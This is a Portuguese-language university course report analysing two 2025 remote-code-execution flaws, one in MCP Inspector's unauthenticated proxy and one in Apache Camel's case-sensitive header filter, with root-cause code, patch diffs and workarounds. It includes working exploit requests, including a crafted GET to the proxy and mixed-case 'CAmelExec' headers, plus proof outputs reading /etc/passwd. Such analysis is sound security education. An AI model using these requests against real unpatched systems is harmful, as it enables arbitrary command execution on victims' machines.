---
title: "EP2. Exploração de CVEs"
subtitle: "MAC0696. Cibersegurança e Privacidade"
date: "2026"
lang: pt-BR
geometry: margin=2.3cm
fontsize: 11pt
---

<!--
  Rascunho do PDF (5–10 páginas). Converter com, por exemplo:
     pandoc pdf/relatorio.md -o relatorio.pdf --from gfm --pdf-engine=xelatex \
            --highlight-style=tango -V colorlinks=true
  As duas CVEs foram estudadas em ambiente 100% local e isolado (containers Docker).
-->

## Integrantes do trio

| Nome | Nº USP |
|------|--------|
| Caio Morais Sales | 12557268 |
| Victor Pereira Feitosa | 8992944 |
| Thainara de Assis Goulart | 13874413 |

## Resumo

Neste trabalho escolhemos duas vulnerabilidades de 2025 que, apesar de levarem ao mesmo
resultado final (execução remota de código), chegam lá por caminhos bem diferentes. A
primeira é a CVE-2025-49596, no MCP Inspector (versões anteriores a 0.14.1): o proxy local
da ferramenta aceita comandos de qualquer origem, sem autenticação, e por isso qualquer página
web pode disparar a execução contra ele. Foi essa a que usamos na demonstração ao vivo. A
segunda é a CVE-2025-27636, no Apache Camel: o filtro que deveria bloquear headers internos do
framework foi implementado com uma comparação sensível a maiúsculas/minúsculas, então um header
com o case "errado" passa batido e acaba controlando o componente `exec`.

Todo o ambiente foi montado em containers Docker isolados, com as portas publicadas apenas em
`127.0.0.1`, e os payloads usados como prova se limitam a comandos inócuos (`id`, `hostname`,
leitura de `/etc/passwd` dentro do próprio container).

---

# CVE-2025-49596 (MCP Inspector)

| | |
|---|---|
| Produto | `@modelcontextprotocol/inspector` |
| Versões afetadas | `< 0.14.1` |
| Correção | `0.14.1` (commit `50df0e1`) |
| Classe | CWE-306 (Missing Authentication for Critical Function) + CORS/DNS-rebinding |
| CVSS (NVD) | 9.4 (crítico) |

O MCP Inspector é a ferramenta oficial para inspecionar e testar servidores MCP (Model
Context Protocol) localmente. Ele é dividido em dois componentes: um cliente, que tem versões
CLI, TUI e Web, e um proxy. A vulnerabilidade que estudamos afeta justamente o cliente Web.

## 1.1 Usando o serviço da maneira esperada

No nosso caso, os dois componentes relevantes são a UI web, em `http://localhost:6274`, e o
proxy (um servidor Express) em `http://localhost:6277`. Esse proxy existe porque o navegador
não consegue falar diretamente com a maioria dos servidores MCP; é ele quem recebe o pedido da
UI, sobe o processo do servidor MCP e intermedia a comunicação entre os dois lados.

O fluxo normal de uso é mais ou menos assim: o desenvolvedor roda `npx
@modelcontextprotocol/inspector` na própria máquina, o que abre a UI web localmente; na
interface, digita o comando do servidor MCP que quer testar (por exemplo, `uvx mcp-server-git
--repository ./meu-repo`); a UI envia esse comando ao proxy; o proxy sobe o processo do servidor
MCP e estabelece comunicação via stdio; a partir daí o Inspector troca mensagens JSON-RPC com o
servidor, listando tools, resources e prompts, e deixa o desenvolvedor chamar cada tool
manualmente para ver a resposta.

## 1.2 Vulnerabilidade e análise de causa-raiz

O problema é que, antes da correção, não existia nenhuma verificação de quem estava chamando o
proxy. Qualquer requisição que chegasse em `localhost:6277` era aceita, não só as que vinham da
própria UI (passo 3 do fluxo acima).

Isso quer dizer que uma página web qualquer, com um pouco de JavaScript embutido, consegue
disparar uma requisição para `localhost:6277` sem que a vítima perceba. Sem token, sem
autenticação de nenhum tipo, o proxy aceita algo como `GET
/sse?transportType=stdio&command=id` e, a partir daí, sobe um processo executando literalmente o
comando recebido na query string. O resultado é RCE: é possível executar qualquer processo com as
mesmas permissões do usuário que estava com o Inspector aberto.

### Onde está o problema no código do MCP Inspector

Olhando o arquivo `server/src/index.ts` da versão 0.14.0, dá para separar a causa em três
partes que, juntas, formam a cadeia de exploração.

Primeiro, não há restrição de origem nas requisições:

```ts
const app = express();
app.use(cors());  // responde Access-Control-Allow-Origin: *
```

A chamada `cors()` é usada sem nenhuma lista de origens autorizadas, o que na prática deixa
páginas de qualquer domínio fazerem requisições ao servidor (dentro, claro, das outras
restrições que o navegador impõe).

Segundo, os endpoints relevantes não exigem autenticação:

```ts
app.get("/stdio", async (req, res) => { ... createTransport(req) ... });  // linha 273
app.get("/sse",   async (req, res) => { ... createTransport(req) ... });  // linha 323
```

Não há middleware algum checando credenciais nessas rotas: basta conseguir acessá-las para pedir
a criação de um transporte. E como são requisições GET, o CORS as trata como "simples", sem
exigir um preflight, o que facilita ainda mais a exploração a partir de uma página maliciosa,
já que o navegador manda a requisição direto, sem checagem prévia.

Terceiro, e mais grave: a função responsável por criar o transporte executa o que vier na
requisição. No caso do transporte stdio:

```ts
if (transportType === "stdio") {
  const command = query.command as string;                // controlado pelo atacante
  const origArgs = shellParseArgs(query.args as string);  // controlado pelo atacante
  const { cmd, args } = findActualExecutable(command, origArgs);
  const transport = new StdioClientTransport({ command: cmd, args, env, stderr: "pipe" });
  await transport.start();   // <-- SPAWN do processo do atacante
  return transport;
}
```

Tanto `command` quanto `args` vêm direto dos parâmetros da requisição HTTP, sem nenhum
tratamento. Quem monta a requisição decide qual programa roda e com quais argumentos; a chamada
`transport.start()` só executa o que foi pedido. Juntando os três pontos, basta uma requisição
bem formada no endpoint `/stdio` (ou `/sse`) para que o Inspector rode qualquer comando na
máquina onde está instalado.

## 1.3 Exploração

A requisição mínima para disparar o problema é:

```
GET http://127.0.0.1:6277/sse?transportType=stdio&command=sh&args=-c%20"id%20>%20/evidence/proof.txt"
```

Testamos duas formas de exploração. A primeira, `exploit.sh`, usa curl direto contra o proxy e
serve para provar o núcleo do RCE isoladamente. A segunda é mais parecida com um cenário real:
uma página `attacker/index.html` com um `exploit.js` que a vítima só precisa abrir: o script
dispara um `fetch()` cross-origin contra o proxy sem que nada na tela indique isso.

Esta é a saída do `exploit.sh`, junto com o que o proxy respondeu no mesmo instante:

```
$ ./exploit.sh
[log] Alvo (proxy do Inspector): http://127.0.0.1:6277
[log] Endpoint: GET /sse?transportType=stdio&command=sh&args=-c "echo CVE-2025-49596 RCE proof via curl sem auth > /evidence/proof.txt; id >> /evidence/proof.txt 2>&1; hostname >> /evidence/proof.txt"
[log] Enviando requisição...
[log] Resposta do servidor: event: endpoint
data: /message?sessionId=090bbaaa-579b-447c-af25-e669989b50d1
[log] RCE confirmado. Conteúdo de evidence/proof.txt:
CVE-2025-49596 RCE proof via curl sem auth
uid=0(root) gid=0(root) groups=0(root)
f69945363089
```

Ao reproduzir o mesmo `fetch()` que o navegador faria (GET com `Origin:
http://localhost:8080`), o proxy respondeu 200, devolveu `Access-Control-Allow-Origin: *` e
criou o `proof.txt` normalmente. Na prática, basta a vítima visitar a página para o comando
rodar, sem precisar clicar em nada.

## 1.4 Workarounds paliativos (antes do patch)

Enquanto a versão corrigida não é adotada, três medidas cobrem boa parte do problema (e,
não por coincidência, mapeiam quase 1:1 para o que o patch oficial acabou fazendo): restringir o
bind a loopback (`HOST=127.0.0.1 npx @modelcontextprotocol/inspector`, publicando portas só em
`127.0.0.1`, como fizemos no nosso compose); isso tira o alvo do alcance da rede local, mas não
protege contra o ataque feito pelo próprio navegador da vítima; colocar uma allowlist de
`Origin` num reverse proxy na frente da porta 6277 (por exemplo, em nginx, `if ($http_origin !~
"^http://(localhost|127\.0\.0\.1):6274$") { return 403; }`), que bloqueia requisições vindas de
sites maliciosos, já que o navegador sempre envia o `Origin` da página atacante; e exigir um
segredo compartilhado via header `Authorization` no proxy.

Além dessas três, vale também não deixar o Inspector aberto em background sem necessidade, rodar
o processo sem privilégios elevados e manter um firewall local ativo. Nenhuma delas corrige a
causa raiz, mas reduzem o estrago se a vulnerabilidade for explorada.

## 1.5 Correção definitiva (commit 50df0e1, lançado em 0.14.1)

O patch muda três coisas em `server/src/index.ts`. A primeira é o bind passar a ser local por
padrão:

```diff
-const server = app.listen(PORT);
+const HOST = process.env.HOST || '127.0.0.1';
+const server = app.listen(PORT, HOST);
```

A segunda introduz um token de sessão obrigatório:

```diff
+const sessionToken = randomBytes(32).toString('hex');
+const authMiddleware = (req, res, next) => {
+  if (authDisabled) return next();
+  const authHeader = req.headers.authorization;
+  if (!authHeader || !authHeader.startsWith('Bearer ')) { sendUnauthorized(); return; }
+  // ...comparação com crypto.timingSafeEqual(providedToken, sessionToken)...
+  next();
+};
```

E a terceira adiciona validação de `Origin`, como proteção contra DNS rebinding:

```diff
+const originValidationMiddleware = (req, res, next) => {
+  const allowed = [`http://localhost:6274`, `http://127.0.0.1:6274`];
+  if (req.headers.origin && !allowed.includes(req.headers.origin)) {
+    res.status(403).json({ error: 'Forbidden - invalid origin' }); return;
+  }
+  next();
+};

-app.get("/sse", async (req, res) => { ... });
+app.get("/sse", originValidationMiddleware, authMiddleware, async (req, res) => { ... });
```

Essas três camadas são aplicadas em `/mcp`, `/stdio`, `/sse`, `/message` e `/config`. Testamos
contra a versão 0.14.1: o mesmo `curl` sem token agora recebe 401 Unauthorized, o mesmo
`fetch()` feito a partir de `localhost:8080` recebe 403 Forbidden - invalid origin, e nenhum
`proof.txt` é criado em nenhum dos dois casos.

---

# Parte II: CVE-2025-27636 (Apache Camel)

## 2.1 O serviço

O Apache Camel é um framework de integração em que rotas ligam uma entrada (`from`) a
processadores ou saídas (`to`) através de componentes. Componentes HTTP (platform-http,
camel-http, jetty, netty-http, servlet, entre outros) recebem requisições externas, e o
componente `exec` executa programas locais, configuráveis por headers do exchange, como
`CamelExecCommandExecutable` e `CamelExecCommandArgs`. Para que um cliente externo não consiga
injetar esses headers internos diretamente, os componentes HTTP aplicam o
`DefaultHeaderFilterStrategy`, que deveria remover qualquer header começando com `Camel` ou
`org.apache.camel`. É esse filtro que, na prática, funciona como a fronteira de segurança entre
o que vem de fora e o que o Camel usa internamente.

| | |
|---|---|
| Produto | Apache Camel (`camel-support`) |
| Versões afetadas | 3.10.0–3.22.3, 4.8.0–4.8.4, 4.10.0–4.10.1 |
| Correção | 3.22.4 / 4.8.5 / 4.10.2 (commit `781491b`) |
| Relacionada | CVE-2025-29891 (mesma causa, via query/form params) |

## 2.2 Análise de causa-raiz (no código-fonte)

O problema está no arquivo `DefaultHeaderFilterStrategy.java`. O padrão usado para reconhecer
headers do Camel é declarado como case-insensitive:

```java
public static final Pattern CAMEL_FILTER_PATTERN
        = Pattern.compile("(?i)(Camel|org\\.apache\\.camel)[.a-zA-z0-9]*");  // (?i) = ignore case
```

Só que existe um atalho de performance em `tryPattern` que ignora esse `(?i)` e faz a
comparação de forma sensível a maiúsculas:

```java
if (pattern == CAMEL_FILTER_PATTERN) {
    boolean match = headerName.startsWith("Camel") || headerName.startsWith("camel")
            || headerName.startsWith("org.apache.camel.");   // CASE-SENSITIVE, só esses prefixos
    if (match) return true;
    // nunca aplica o regex (?i): o atalho curto-circuita
} else if (pattern.matcher(headerName).matches()) { return true; }
```

Um header escrito como `CAmelExecCommandExecutable`, com o segundo caractere em maiúscula, não
bate nem com `Camel` nem com `camel`, então não é filtrado. O detalhe é que os headers da
`Message` vivem num `CaseInsensitiveMap`, e por isso o componente `exec` continua resolvendo esse
mesmo header como `CamelExecCommandExecutable` e usando seu valor para sobrescrever o executável
a ser chamado. Em outras palavras, o filtro trata o case como relevante, mas quem consome o
header depois trata o case como irrelevante. É exatamente nessa discrepância entre as duas
etapas que mora o bypass: um header com o case "torto" passa pelo filtro e, mesmo assim, ainda é
entendido do jeito que o atacante quer pelo componente `exec`.

O caminho HTTP é afetado porque sua estratégia de filtro roda em modo lowerCase:

```java
public class PlatformHttpHeaderFilterStrategy extends DefaultHeaderFilterStrategy {
    protected void initialize() { setLowerCase(true); /* ... */ }
}
```

## 2.3 Exploração

Montamos uma rota mínima para testar: `from("platform-http:/run").to("exec:echo?args=rota-configurou-echo-benigno")`.
Esta é a evidência capturada contra o Camel 4.8.4, saída real do `poc.sh`:

```
[2] 'CamelExecCommandExecutable: id'  (case canônico)             -> rota-configurou-echo-benigno   (FILTRADO)
[3] 'CAmelExecCommandExecutable: id' + 'CAmelExecCommandArgs: -a' -> uid=0(root) gid=0(root) groups=0(root)
[4] 'CAmelExecCommandExecutable: cat' + '...Args: /etc/passwd'    -> root:x:0:0:root:/root:/bin/bash ...
```

No caso [2], com o case canônico, o header é barrado e a rota só executa o `echo` que ela mesma
configurou. Já nos casos [3] e [4], com o case alterado, o header passa pelo filtro e o comando
do atacante é executado de fato: esse é o bypass que resulta em RCE.

Vale registrar a CVE-2025-29891, que tem a mesma causa-raiz mas chega por outra porta: alguns
componentes HTTP mapeiam parâmetros de query ou de formulário diretamente para headers, então um
simples `?CAmelExecCommandExecutable=...` na URL alcança o mesmo sink sem nem precisar manipular
headers manualmente. O mesmo commit corrige as duas vulnerabilidades de uma vez.

## 2.4 Workarounds paliativos

A correção definitiva é atualizar para 3.22.4, 4.8.5 ou 4.10.2 (dependendo da série usada). Até
lá, o mais importante é não expor componentes sensíveis como `exec` ou SpEL diretamente atrás de
endpoints HTTP. Também ajuda aplicar, logo após o `from`, um `removeHeaders("Camel*")` ou montar
uma allowlist explícita dos headers aceitos. Para cobrir também a CVE-2025-29891, filtrar da
mesma forma os parâmetros de query.

## 2.5 Correção definitiva (commit 781491b)

O patch resolve o problema restaurando o comportamento case-insensitive dentro do próprio
atalho, quando o modo `lowerCase` está ativo:

```diff
 if (pattern == CAMEL_FILTER_PATTERN) {
     boolean match = headerName.startsWith("Camel") || headerName.startsWith("camel")
             || headerName.startsWith("org.apache.camel.");
     if (match) return true;
+    if (lowerCase) {
+        if (lower == null) lower = headerName.toLowerCase();
+        match = lower.startsWith("camel") || lower.startsWith("org.apache.camel.");
+        if (match) return true;
+    }
 } else if (pattern.matcher(headerName).matches()) { return true; }
```

Com essa mudança, `CAmelExecCommandExecutable` é convertido para minúsculas
(`camelexeccommandexecutable`), bate com o prefixo `camel` e passa a ser filtrado normalmente. A
mesma correção foi replicada em `evalFilterMatch`. Testamos contra o Camel 4.8.5 e confirmamos
que o mesmo ataque dos casos [3] e [4] volta a cair no comportamento esperado: a rota só retorna
o `echo` benigno, sem executar nada do atacante.

---

# Créditos e referências

Para a CVE-2025-49596, usamos como base o advisory GHSA-7f8r-222p-6f5g do repositório
`modelcontextprotocol/inspector`, a divulgação original feita pela Oligo Security (relatório
público "MCP Inspector RCE", 2025) e o commit de correção
`50df0e1ec488f3983740b4d28d2a968f12eb8979`.

Para a CVE-2025-27636 e a CVE-2025-29891, usamos os advisories oficiais do Apache Camel e o
commit de correção `781491b446921341f87a13824be4f7b5063776fc` (CAMEL-21828, de Claus Ibsen).

Os trechos de código citados vêm das versões vulneráveis (`inspector@0.14.0`,
`camel-4.10.1`/`4.8.4`) e dos diffs dos respectivos patches. Os PoCs (página atacante,
`exploit.sh`, `poc.sh` e a rota de teste do Camel) foram escritos pelo grupo a partir dessas
fontes.
